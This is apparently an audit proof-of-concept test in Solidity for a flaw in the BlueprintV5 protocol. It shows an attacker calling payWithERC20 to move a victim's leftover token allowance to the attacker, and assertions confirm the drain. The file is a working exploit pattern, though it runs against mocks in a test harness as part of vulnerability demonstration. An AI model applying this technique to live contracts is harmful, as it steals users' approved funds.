// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9104_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal protocol use leaves residual allowance to BlueprintV5.
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker spends the victim's residual allowance directly.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not drain residual allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds approved funds");
    }
}
